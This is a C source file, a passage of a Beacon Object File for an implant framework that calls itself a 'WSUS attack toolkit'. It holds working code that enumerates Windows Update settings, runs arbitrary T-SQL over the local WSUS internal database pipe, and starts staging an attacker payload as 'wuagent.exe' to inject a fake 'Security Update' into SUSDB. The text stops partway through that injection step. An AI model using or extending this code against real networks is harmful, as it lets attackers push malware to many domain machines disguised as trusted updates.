/*
 * wsusbof — WSUS attack toolkit as Beacon Object Files.
 *
 * Actions:
 *   locate                      - dump this host's WSUS server + WU client config
 *   test                        - TDS handshake probe against the local WID pipe
 *   query                       - arbitrary T-SQL against the local WID pipe
 *   create / approve / check / delete - SUSDB update injection (step 2)
 */

#include <windows.h>
#include "beacon.h"

#define WSUSBOF_BUILD "20261221c-dupmember"

/* single translation unit: the TDS stack is compiled in with the BOF */
#include "../tds/tds.c"

/* ---------------- DFR ---------------- */
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegOpenKeyExA(HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegQueryValueExA(HKEY, LPCSTR, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegEnumValueA(HKEY, DWORD, LPSTR, LPDWORD, LPDWORD, LPDWORD, LPBYTE, LPDWORD);
DECLSPEC_IMPORT LONG   WINAPI ADVAPI32$RegCloseKey(HKEY);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$GetProcessHeap(void);
DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$HeapAlloc(HANDLE, DWORD, SIZE_T);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$HeapFree(HANDLE, DWORD, LPVOID);
DECLSPEC_IMPORT HANDLE WINAPI KERNEL32$CreateFileA(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$ReadFile(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CloseHandle(HANDLE);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$GetFileSizeEx(HANDLE, PLARGE_INTEGER);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$CopyFileA(LPCSTR, LPCSTR, BOOL);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$DeleteFileA(LPCSTR);
DECLSPEC_IMPORT BOOL   WINAPI KERNEL32$GetComputerNameExA(COMPUTER_NAME_FORMAT, LPSTR, LPDWORD);
DECLSPEC_IMPORT VOID   WINAPI KERNEL32$GetSystemTime(LPSYSTEMTIME);
DECLSPEC_IMPORT DWORD  WINAPI KERNEL32$GetLastError(void);
DECLSPEC_IMPORT LONG   WINAPI RPCRT4$UuidCreate(GUID *);
/* bcrypt.dll exports undecorated names only (no A/W split); algorithm IDs are wide strings */
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptOpenAlgorithmProvider(HANDLE *, LPCWSTR, LPCWSTR, ULONG);
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptCloseAlgorithmProvider(HANDLE, ULONG);
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptCreateHash(HANDLE, HANDLE *, PUCHAR, ULONG, PUCHAR, ULONG, ULONG);
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptDestroyHash(HANDLE);
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptHashData(HANDLE, PUCHAR, ULONG, ULONG);
DECLSPEC_IMPORT LONG   WINAPI BCRYPT$BCryptFinishHash(HANDLE, PUCHAR, ULONG, ULONG);

#define HALLOC(sz) KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, (SIZE_T)(sz))
#define HFREE(p)   KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, (p))

/* well-known WSUS constants (Local Update Publisher ecosystem, not tool-specific) */
#define WSUS_REGSETUP       "SOFTWARE\\Microsoft\\Update Services\\Server\\Setup"
#define PUBLISHER_GUID      "395392a0-19c0-48b7-a927-f7c15066d905"
#define WIN_CATEGORY_GUID   "0fa1201d-4330-4fa8-8ae9-b877473b6441"

/* ---------------- tiny string helpers (no CRT) ---------------- */
/* xstrlen/xmemcpy/xmalloc/xfree come from the inlined TDS stack (tds.c) */
static int xstreq(const char *a, const char *b)
{
    if (!a || !b) return 0;
    while (*a && *b && *a == *b) { a++; b++; }
    return *a == 0 && *b == 0;
}

static int xstrcontains(const char *hay, const char *needle)
{
    unsigned int hl, nl, i, j;
    if (!hay || !needle) return 0;
    hl = xstrlen(hay); nl = xstrlen(needle);
    if (nl == 0 || hl < nl) return 0;
    for (i = 0; i + nl <= hl; i++) {
        for (j = 0; j < nl && hay[i + j] == needle[j]; j++) ;
        if (j == nl) return 1;
    }
    return 0;
}

static long xatol(const char *s)
{
    long v = 0; int neg = 0;
    if (!s) return 0;
    if (*s == '-') { neg = 1; s++; }
    while (*s >= '0' && *s <= '9') { v = v * 10 + (*s - '0'); s++; }
    return neg ? -v : v;
}

static int looks_like_guid(const char *s)
{
    int i;
    if (!s || xstrlen(s) != 36) return 0;
    for (i = 0; i < 36; i++) {
        if (i == 8 || i == 13 || i == 18 || i == 23) {
            if (s[i] != '-') return 0;
        } else {
            char c = s[i];
            if (!((c >= '0' && c <= '9') || (c >= 'a' && c <= 'f') || (c >= 'A' && c <= 'F')))
                return 0;
        }
    }
    return 1;
}

static void guid_str(const GUID *g, char *o)
{
    static const char hx[] = "0123456789abcdef";
    unsigned int v; int i, j = 0;

    v = g->Data1; for (i = 28; i >= 0; i -= 4) o[j++] = hx[(v >> i) & 0xF];
    o[j++] = '-';
    v = g->Data2; for (i = 12; i >= 0; i -= 4) o[j++] = hx[(v >> i) & 0xF];
    o[j++] = '-';
    v = g->Data3; for (i = 12; i >= 0; i -= 4) o[j++] = hx[(v >> i) & 0xF];
    o[j++] = '-';
    for (i = 0; i < 2; i++) { o[j++] = hx[g->Data4[i] >> 4]; o[j++] = hx[g->Data4[i] & 0xF]; }
    o[j++] = '-';
    for (i = 2; i < 8; i++) { o[j++] = hx[g->Data4[i] >> 4]; o[j++] = hx[g->Data4[i] & 0xF]; }
    o[j] = 0;
}

static void b64_encode(const unsigned char *in, unsigned int n, char *out)
{
    static const char tb[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    unsigned int i = 0, j = 0;

    while (i + 2 < n) {
        unsigned int v = (in[i] << 16) | (in[i + 1] << 8) | in[i + 2];
        out[j++] = tb[(v >> 18) & 63]; out[j++] = tb[(v >> 12) & 63];
        out[j++] = tb[(v >> 6) & 63];  out[j++] = tb[v & 63];
        i += 3;
    }
    if (i < n) {
        unsigned int v = in[i] << 16;
        if (i + 1 < n) v |= in[i + 1] << 8;
        out[j++] = tb[(v >> 18) & 63];
        out[j++] = tb[(v >> 12) & 63];
        out[j++] = (i + 1 < n) ? tb[(v >> 6) & 63] : '=';
        out[j++] = '=';
    }
    out[j] = 0;
}

/* ---------------- sbuf: heap string builder (no CRT printf) ---------------- */
typedef struct { char *p; size_t len; size_t cap; int oom; } sbuf;

static void sb_grow(sbuf *s, size_t need)
{
    size_t nc; char *np;
    if (s->oom || (s->p && s->len + need + 1 <= s->cap)) return;
    nc = s->cap ? s->cap : 512;
    while (nc < s->len + need + 1) nc *= 2;
    np = (char *)xmalloc(nc);
    if (!np) { s->oom = 1; return; }
    if (s->p) { xmemcpy(np, s->p, s->len); xfree(s->p); }
    s->p = np; s->cap = nc; s->p[s->len] = 0;
}

static void sb_putn(sbuf *s, const char *t, size_t n)
{
    sb_grow(s, n);
    if (s->oom) return;
    xmemcpy(s->p + s->len, t, n);
    s->len += n;
    s->p[s->len] = 0;
}

static void sb_puts(sbuf *s, const char *t) { sb_putn(s, t, xstrlen(t)); }
static void sb_putc(sbuf *s, char c)        { sb_putn(s, &c, 1); }

static void sb_putd(sbuf *s, unsigned long long v)
{
    char t[24]; int i = 0;
    do { t[i++] = (char)('0' + (v % 10)); v /= 10; } while (v);
    while (i) sb_putc(s, t[--i]);
}

/* T-SQL literal escaping: double embedded single quotes */
static void sb_put_sql(sbuf *s, const char *t)
{
    for (; *t; t++) { if (*t == '\'') sb_putc(s, '\''); sb_putc(s, *t); }
}

/* single HTML-encode pass (& < > " ') */
static void sb_put_html1(sbuf *s, const char *t)
{
    for (; *t; t++) {
        switch (*t) {
        case '&':  sb_puts(s, "&amp;");  break;
        case '<':  sb_puts(s, "&lt;");   break;
        case '>':  sb_puts(s, "&gt;");   break;
        case '"':  sb_puts(s, "&quot;"); break;
        case '\'': sb_puts(s, "&#39;");  break;
        default:   sb_putc(s, *t);
        }
    }
}

static void sb_free(sbuf *s)
{
    if (s->p) xfree(s->p);
    s->p = NULL; s->len = 0; s->cap = 0; s->oom = 0;
}

/* double HTML-encode: what the WU client's XML layer expects for command args */
static void sb_put_html2(sbuf *s, const char *t)
{
    sbuf tmp = {0};
    sb_put_html1(&tmp, t);
    sb_put_html1(s, tmp.p ? tmp.p : "");
    sb_free(&tmp);
}

/* ---------------- usage ---------------- */
static void usage(void)
{
    BeaconPrintf(CALLBACK_OUTPUT, "wsusbof - WSUS attack toolkit (BOF) build " WSUSBOF_BUILD);
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof locate                                  : dump WSUS server + WU client config of this host");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof test [pipe] [db]                        : TDS handshake + SELECT @@VERSION over the WID pipe");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof query [pipe] [db] \"<sql>\"              : run arbitrary T-SQL against the WID pipe");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof create [pipe] [db] <payload> <args> <title> <kb>");
    BeaconPrintf(CALLBACK_OUTPUT, "              : stage payload + inject update into SUSDB (prints the bundle UpdateID)");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof approve [pipe] [db] <updateid> <computer> [groupname] [approver]");
    BeaconPrintf(CALLBACK_OUTPUT, "              : create/lookup group, add target, approve update (default group: InjectGroup)");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof check [pipe] [db] <updateid> [computer]  : deployment status of an injected update");
    BeaconPrintf(CALLBACK_OUTPUT, "  wsusbof delete [pipe] [db] <updateid> [computer] [groupname] [keepgroup 0|1]");
    BeaconPrintf(CALLBACK_OUTPUT, "              : decline + delete update, remove target from group, delete group + staged file");
}

/* ---------------- registry value printing ---------------- */
static void print_value(const char *name, DWORD type, BYTE *data, DWORD len, DWORD cap)
{
    switch (type) {
    case REG_SZ:
    case REG_EXPAND_SZ:
        /* registry data is not guaranteed NUL-terminated */
        if (len < cap) data[len] = 0;
        else data[cap - 1] = 0;
        BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : %s", name, (const char *)data);
        break;
    case REG_DWORD:
        if (len >= 4) {
            DWORD v = *(DWORD *)data;
            BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : %u (0x%x)", name, v, v);
        }
        break;
    case REG_QWORD:
        if (len >= 8) {
            DWORD lo = *(DWORD *)data;
            DWORD hi = *(DWORD *)(data + 4);
            BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : 0x%08x%08x", name, hi, lo);
        }
        break;
    default:
        BeaconPrintf(CALLBACK_OUTPUT, "    %-28s : (type %u, %u bytes)", name, type, len);
        break;
    }
}

/* Dump every value under HKLM\<path>. Returns 1 if the key exists. */
static int dump_key(const char *label, const char *path)
{
    HKEY hk = NULL;
    LONG rc;
    DWORD idx = 0;
    char *name = NULL;
    BYTE *data = NULL;
    DWORD cap = 65537; /* +1: room to force-terminate REG_SZ */

    rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, path, 0, KEY_QUERY_VALUE, &hk);
    if (rc != ERROR_SUCCESS) {
        BeaconPrintf(CALLBACK_OUTPUT, "[-] %s: key not present (HKLM\\%s)", label, path);
        return 0;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] %s (HKLM\\%s)", label, path);

    name = (char *)HALLOC(1024);
    data = (BYTE *)HALLOC(cap);
    if (!name || !data) {
        BeaconPrintf(CALLBACK_ERROR, "[!] out of memory");
        goto out;
    }

    for (;;) {
        DWORD nameLen = 1024;
        DWORD dataLen = cap;
        DWORD type = 0;

        rc = ADVAPI32$RegEnumValueA(hk, idx, name, &nameLen, NULL, &type, data, &dataLen);
        if (rc == ERROR_NO_MORE_ITEMS)
            break;
        if (rc == ERROR_MORE_DATA) {
            BeaconPrintf(CALLBACK_OUTPUT, "    (value %u skipped: buffer too small)", idx);
            idx++;
            continue;
        }
        if (rc != ERROR_SUCCESS)
            break;

        print_value(name, type, data, dataLen, cap);
        idx++;
    }

    if (idx == 0)
        BeaconPrintf(CALLBACK_OUTPUT, "    (no values)");

out:
    if (name) HFREE(name);
    if (data) HFREE(data);
    ADVAPI32$RegCloseKey(hk);
    return 1;
}

/* heap-allocated REG_SZ read, or NULL */
static char *reg_read_str(const char *path, const char *value)
{
    HKEY hk = NULL;
    char *buf = NULL;
    DWORD len = 0, type = 0;
    LONG rc;

    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, path, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS)
        return NULL;
    rc = ADVAPI32$RegQueryValueExA(hk, value, NULL, &type, NULL, &len);
    if (rc != ERROR_SUCCESS || (type != REG_SZ && type != REG_EXPAND_SZ) || len == 0)
        goto out;
    buf = (char *)HALLOC(len + 1);
    if (!buf) goto out;
    rc = ADVAPI32$RegQueryValueExA(hk, value, NULL, &type, (LPBYTE)buf, &len);
    if (rc != ERROR_SUCCESS) { HFREE(buf); buf = NULL; goto out; }
    buf[len] = 0;
out:
    ADVAPI32$RegCloseKey(hk);
    return buf;
}

static DWORD reg_read_dword(const char *path, const char *value, DWORD def)
{
    HKEY hk = NULL;
    DWORD v = def, len = 4, type = 0;

    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, path, 0, KEY_QUERY_VALUE, &hk) != ERROR_SUCCESS)
        return def;
    if (ADVAPI32$RegQueryValueExA(hk, value, NULL, &type, (LPBYTE)&v, &len) != ERROR_SUCCESS)
        v = def;
    ADVAPI32$RegCloseKey(hk);
    return v;
}

/* ---------------- locate ---------------- */
static void action_locate(void)
{
    HKEY hk = NULL;
    DWORD type = 0, len = 0;
    int server_present;

    BeaconPrintf(CALLBACK_OUTPUT, "=== wsusbof locate: WSUS posture of this host ===");

    server_present = dump_key("WSUS server config",
                              "SOFTWARE\\Microsoft\\Update Services\\Server\\Setup");
    dump_key("WU policy (domain)", "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate");
    dump_key("WU policy / Auto Update", "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU");

    /* --- server-side interpretation: which DB backend? --- */
    if (server_present &&
        ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Update Services\\Server\\Setup",
                               0, KEY_QUERY_VALUE, &hk) == ERROR_SUCCESS) {
        char vServer[600];
        len = sizeof(vServer);
        if (ADVAPI32$RegQueryValueExA(hk, "SqlServerName", NULL, &type, (LPBYTE)vServer, &len) == ERROR_SUCCESS) {
            vServer[len < sizeof(vServer) ? len : sizeof(vServer) - 1] = 0;
            if (xstrcontains(vServer, "##WID"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: Windows Internal Database -> local pipe \\\\.\\pipe\\MICROSOFT##WID\\tsql\\query (run create/approve from this host)");
            else if (xstrcontains(vServer, "##SSEE"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: legacy WID (WSUS 3.0 era) -> local pipe \\\\.\\pipe\\MSSQL$MICROSOFT##SSEE\\sql\\query");
            else
                BeaconPrintf(CALLBACK_OUTPUT, "[*] WSUS backend: full SQL instance '%s' (remote TDS possible)", vServer);
        }
        ADVAPI32$RegCloseKey(hk);
    }

    /* --- client-side interpretation: where does this host's WU traffic go? --- */
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate",
                               0, KEY_QUERY_VALUE, &hk) == ERROR_SUCCESS) {
        char wuServer[600];
        len = sizeof(wuServer);
        if (ADVAPI32$RegQueryValueExA(hk, "WUServer", NULL, &type, (LPBYTE)wuServer, &len) == ERROR_SUCCESS) {
            wuServer[len < sizeof(wuServer) ? len : sizeof(wuServer) - 1] = 0;
            BeaconPrintf(CALLBACK_OUTPUT, "[*] This host's WU traffic -> %s", wuServer);
            if (xstrcontains(wuServer, "http://"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheme is HTTP -> MITM interception viable in this segment");
            else if (xstrcontains(wuServer, "https://"))
                BeaconPrintf(CALLBACK_OUTPUT, "[*] Scheme is HTTPS -> interception needs a cert valid for that host (ESC17-class)");
        }

        {
            DWORD useWu = 0;
            len = 4;
            if (ADVAPI32$RegQueryValueExA(hk, "UseWUServer", NULL, &type, (LPBYTE)&useWu, &len) == ERROR_SUCCESS &&
                useWu == 1)
                BeaconPrintf(CALLBACK_OUTPUT, "[*] UseWUServer=1 -> WU traffic is pinned to the WSUS server (not Microsoft Update)");
        }
        ADVAPI32$RegCloseKey(hk);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "=== locate complete ===");
}

/* ---------------- test (TDS smoke) ----------------
 * wsusbof test [pipe-name] [database]
 * Opens the WID named pipe, runs the full TDS handshake (PRELOGIN +
 * LOGIN7/SSPI + batch) and prints SELECT @@VERSION. This is the wire-level
 * verification entry point — run it on the WSUS host itself.
 */
static unsigned short *a2u_alloc(const char *s)
{
    unsigned int n = xstrlen(s), i;
    unsigned short *w = (unsigned short *)xmalloc((size_t)(n + 1) * 2);
    if (!w) return NULL;
    for (i = 0; i < n; i++) w[i] = (unsigned short)s[i];
    w[n] = 0;
    return w;
}

static void print_result_messages(tds_result *r)
{
    tds_msg *m;
    for (m = r->errors; m; m = m->next)
        BeaconPrintf(CALLBACK_ERROR, "[!] SQL error %ld sev %d: %s", m->msgno, m->severity, m->text);
    for (m = r->infos; m; m = m->next)
        BeaconPrintf(CALLBACK_OUTPUT, "[i] %s", m->text);
}

static void action_test(datap *parser)
{
    char *pipe = BeaconDataExtract(parser, NULL);
    char *db   = BeaconDataExtract(parser, NULL);
    tds_conn *c = NULL;
    tds_result *r = NULL;
    unsigned short *sql = NULL;
    int rc, i;

    if (!pipe || !*pipe) pipe = "\\\\.\\pipe\\MICROSOFT##WID\\tsql\\query";
    if (!db || !*db)     db   = "SUSDB";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof test (build %s): pipe=%s db=%s", WSUSBOF_BUILD, pipe, db);

    rc = tds_connect_pipe(pipe, db, &c);
    if (rc != TDS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[!] connect/handshake failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] TDS login OK (PRELOGIN + SSPI + LOGINACK)");

    sql = a2u_alloc("SELECT @@VERSION");
    if (!sql) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); tds_close(c); return; }

    rc = tds_sqlbatch(c, sql, &r, NULL);
    xfree(sql);
    if (r) {
        print_result_messages(r);
        for (i = 0; i < 32; i++)
            if (r->cells[i]) BeaconPrintf(CALLBACK_OUTPUT, "[+] %s", r->cells[i]);
        tds_result_free(r);
    }
    if (rc != TDS_OK) {
        if (rc != TDS_ERR_SQLERROR)
            BeaconPrintf(CALLBACK_ERROR, "[!] batch failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] batch OK — TDS stack verified against live WID");
    tds_close(c);
}

/* ---------------- query (arbitrary T-SQL) ----------------
 * wsusbof query [pipe] [db] "<sql>"
 * Runs any T-SQL batch against the local WID and streams rows. This is
 * the core capability: step-two SUSDB work (schema introspection and the
 * injection sequences) runs through this path.
 */
static void row_printer(tds_result *r, unsigned int ncols)
{
    unsigned int i;
    BeaconPrintf(CALLBACK_OUTPUT, "  > ");
    for (i = 0; i < ncols && i < 32; i++)
        BeaconPrintf(CALLBACK_OUTPUT, "%s%s", r->cells[i] ? r->cells[i] : "NULL",
                     (i + 1 < ncols && i + 1 < 32) ? " | " : "");
}

static void action_query(datap *parser)
{
    char *pipe = BeaconDataExtract(parser, NULL);
    char *db   = BeaconDataExtract(parser, NULL);
    char *sql  = BeaconDataExtract(parser, NULL);
    tds_conn *c = NULL;
    tds_result *r = NULL;
    unsigned short *wsql = NULL;
    int rc;

    if (!sql || !*sql) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof query [pipe] [db] \"<sql>\"");
        return;
    }
    if (!pipe || !*pipe) pipe = "\\\\.\\pipe\\MICROSOFT##WID\\tsql\\query";
    if (!db || !*db)     db   = "SUSDB";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof query: db=%s sql=%s", db, sql);

    rc = tds_connect_pipe(pipe, db, &c);
    if (rc != TDS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[!] connect/handshake failed (%d): %s", rc, tds_last_error(c));
        tds_close(c);
        return;
    }

    wsql = a2u_alloc(sql);
    if (!wsql) { BeaconPrintf(CALLBACK_ERROR, "[!] oom"); tds_close(c); return; }

    rc = tds_sqlbatch(c, wsql, &r, row_printer);
    xfree(wsql);
    if (r) {
        print_result_messages(r);
        if (rc == TDS_OK)
            BeaconPrintf(CALLBACK_OUTPUT, "[+] %lu row(s)", r->row_count);
        tds_result_free(r);
    }
    if (rc != TDS_OK && rc != TDS_ERR_SQLERROR)
        BeaconPrintf(CALLBACK_ERROR, "[!] batch failed (%d): %s", rc, tds_last_error(c));
    tds_close(c);
}

/* ================================================================
 * step 2 — SUSDB update injection
 * ================================================================ */

/* run one ASCII SQL batch; on success optionally hand the last-row result
 * to the caller (caller frees). Returns 1 on clean DONE. */
static int sql_ok(tds_conn *c, const char *sql, tds_result **keep)
{
    tds_result *r = NULL;
    int rc;

    if (keep) *keep = NULL;
    {
        unsigned short *w = a2u_alloc(sql);
        if (!w) return 0;
        rc = tds_sqlbatch(c, w, &r, NULL);
        xfree(w);
    }
    if (r) {
        print_result_messages(r);
        if (keep) *keep = r; else tds_result_free(r);
    }
    if (rc != TDS_OK) {
        /* tds_sqlbatch keeps *out even on mid-stream parse failures (so any
         * ERROR/INFO text already printed above) — name the failure itself */
        BeaconPrintf(CALLBACK_ERROR, "[!] batch failed (%d): %s", rc, tds_last_error(c));
    }
    return rc == TDS_OK;
}

/* stream a file through SHA1 + SHA256 (bcrypt), report size */
static int hash_file(const char *path, unsigned char *sha1, unsigned char *sha256,
                     unsigned long long *psize)
{
    HANDLE f = INVALID_HANDLE_VALUE, hA1 = NULL, hA2 = NULL, hH1 = NULL, hH2 = NULL;
    unsigned char *buf = NULL;
    LARGE_INTEGER sz;
    DWORD n;
    LONG st;
    int ok = 0;

    f = KERNEL32$CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return 0;
    if (!KERNEL32$GetFileSizeEx(f, &sz)) goto out;
    *psize = (unsigned long long)sz.QuadPart;

    st = BCRYPT$BCryptOpenAlgorithmProvider(&hA1, L"SHA1", NULL, 0);
    if (st) goto out;
    st = BCRYPT$BCryptOpenAlgorithmProvider(&hA2, L"SHA256", NULL, 0);
    if (st) goto out;
    st = BCRYPT$BCryptCreateHash(hA1, &hH1, NULL, 0, NULL, 0, 0);
    if (st) goto out;
    st = BCRYPT$BCryptCreateHash(hA2, &hH2, NULL, 0, NULL, 0, 0);
    if (st) goto out;

    buf = (unsigned char *)HALLOC(65536);
    if (!buf) goto out;

    for (;;) {
        if (!KERNEL32$ReadFile(f, buf, 65536, &n, NULL)) goto out;
        if (n == 0) break;
        st = BCRYPT$BCryptHashData(hH1, buf, n, 0);
        if (st) goto out;
        st = BCRYPT$BCryptHashData(hH2, buf, n, 0);
        if (st) goto out;
    }

    st = BCRYPT$BCryptFinishHash(hH1, sha1, 20, 0);
    if (st) goto out;
    st = BCRYPT$BCryptFinishHash(hH2, sha256, 32, 0);
    if (st) goto out;
    ok = 1;

out:
    if (buf) HFREE(buf);
    if (hH1) BCRYPT$BCryptDestroyHash(hH1);
    if (hH2) BCRYPT$BCryptDestroyHash(hH2);
    if (hA1) BCRYPT$BCryptCloseAlgorithmProvider(hA1, 0);
    if (hA2) BCRYPT$BCryptCloseAlgorithmProvider(hA2, 0);
    KERNEL32$CloseHandle(f);
    return ok;
}

/* connect via the [pipe] [db] optionals every step-2 action takes; then put
 * the session into the strict-ANSI mode SUSDB needs — spImportUpdate INSERTs
 * into tables with indexes on computed columns, which fail with error 1934
 * unless CONCAT_NULL_YIELDS_NULL/ANSI_WARNINGS/ANSI_PADDING/QUOTED_IDENTI-
 * FIER/ANSI_NULLS/ARITHABORT are ON (raw TDS sessions default them OFF). */
static int tds_default_connect(const char *pipe, const char *db, tds_conn **out)
{
    if (!pipe || !*pipe) pipe = "\\\\.\\pipe\\MICROSOFT##WID\\tsql\\query";
    if (!db || !*db)     db   = "SUSDB";
    if (tds_connect_pipe(pipe, db, out) != TDS_OK) {
        BeaconPrintf(CALLBACK_ERROR, "[!] connect/handshake failed: %s", tds_last_error(*out));
        tds_close(*out);
        return 0;
    }
    return sql_ok(*out,
                  "SET QUOTED_IDENTIFIER ON\n"
                  "SET ANSI_NULLS ON\n"
                  "SET ANSI_PADDING ON\n"
                  "SET ANSI_WARNINGS ON\n"
                  "SET CONCAT_NULL_YIELDS_NULL ON\n"
                  "SET ARITHABORT ON\n"
                  "SET NUMERIC_ROUNDABORT OFF", NULL);
}

/* ---------------- create ----------------
 * stages <payload> as <ContentDir>\WsusContent\wuagent.exe, then injects
 * the classic two-level fake update into SUSDB:
 *   inner "update" (CommandLineInstallation handler, rev 202)
 *   -> spImportUpdate, 3x spSaveXmlFragment, spSetBatchURL, spDeploymentAutomation
 *   bundle (rev 204, bundles the inner update)
 *   -> spImportUpdate, 3x spSaveXmlFragment, spDeploymentAutomation
 * prints the bundle UpdateID used by approve/check/delete.
 */
static void action_create(datap *parser)
{
    char *pipe   = BeaconDataExtract(parser, NULL);
    char *db     = BeaconDataExtract(parser, NULL);
    char *payload = BeaconDataExtract(parser, NULL);
    char *pargs  = BeaconDataExtract(parser, NULL);
    char *title  = BeaconDataExtract(parser, NULL);
    char *kb     = BeaconDataExtract(parser, NULL);

    char *contentdir = NULL, sha1b64[32], sha256b64[56], dstr[16];
    char gupd[40], gbun[40], fqdn[1024];
    unsigned char sha1[20], sha256[32];
    unsigned long long size = 0;
    GUID gUpdate, gBundle;
    SYSTEMTIME st;
    DWORD ssl, port, fqdnLen = sizeof(fqdn);
    tds_conn *c = NULL;
    tds_result *r = NULL;
    sbuf q = {0}, dst = {0};
    long revInner = 0, revBundle = 0;

    if (!payload || !*payload) {
        BeaconPrintf(CALLBACK_ERROR, "[!] usage: wsusbof create [pipe] [db] <payload> <args> <title> <kb>");
        return;
    }
    if (!pargs) pargs = "";
    if (!title || !*title) title = "Security Update";
    if (!kb) kb = "";

    BeaconPrintf(CALLBACK_OUTPUT, "[*] wsusbof create: payload=%s args=%s title=%s kb=%s",
                 payload, pargs, title, kb);

    contentdir = reg_read_str(WSUS_REGSETUP, "ContentDir");
    if (!contentdir || !*contentdir) {
        BeaconPrintf(CALLBACK_ERROR, "[!] no WSUS ContentDir in registry — is this the WSUS server?");
        if (contentdir) HFREE(contentdir);
        return;
    }
    sb_puts(&dst, contentdir);
    if (dst.p && dst.p[dst.len - 1] == '\\') dst.len--;
    sb_puts(&dst, "\\WsusContent\\wuagent.exe");

    if (!KERNEL32$CopyFileA(payload, dst.p ? dst.p : "", FALSE)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] failed to stage payload to %s (err %lu: bad payload path / no write access to content dir / not elevated)",
                     dst.p ? dst.p : "(oom)", KERNEL32$GetLastError());
        goto fail;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] payload staged: %s", dst.p);

    if (!hash_file(payload, sha1, sha256, &size)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] failed to hash %s", payload);
        goto fail;
    }
    b64_encode(sha1, 20, sha1b64);
    b64_encode(sha256, 32, sha256b64);
    BeaconPrintf(CALLBACK_OUTPUT, "[+] %llu bytes, SHA1 %s", size, sha1b64);

    if (RPCRT4$UuidCreate(&gUpdate) != 0 || RPCRT4$UuidCreate(&gBundle) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "[!] UuidCreate failed");
        goto fail;
    }
    guid_str(&gUpdate, gupd);
    guid_str(&gBundle, gbun);

    KERNEL32$GetSystemTime(&st);
    /* YYYY-MM-DD */
    dstr[0] = '0' + (st.wYear / 1000) % 10;
    dstr[1] = '0' + (st.wYear / 100) % 10;
    dstr[2] = '0' + (st.wYear / 10) % 10;
    dstr[3] = '0' + st.wYear % 10;
    dstr[4] = '-';
    dstr[5] = '0' + st.wMonth / 10; dstr[6] = '0' + st.wMonth % 10;
    dstr[7] = '-';
    dstr[8] = '0' + st.wDay / 10; dstr[9] = '0' + st.wDay % 10;
    dstr[10] = 0;

    if (!KERNEL32$GetComputerNameExA(ComputerNameDnsFullyQualified, fqdn, &fqdnLen)) {
        BeaconPrintf(CALLBACK_ERROR, "[!] GetComputerNameExA failed");
        goto fail;
    }

    ssl  = reg_read_dword(WSUS_REGSETUP, "UsingSSL", 0);
    port = reg_read_dword(WSUS_REGSETUP, "PortNumber", ssl ? 8531 : 8530);

    if (!tds_default_connect(pipe, db, &c)) goto fail;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] TDS login OK — starting SUSDB injection");

    /* ---- 1. import inner update (rev 202) ---- */
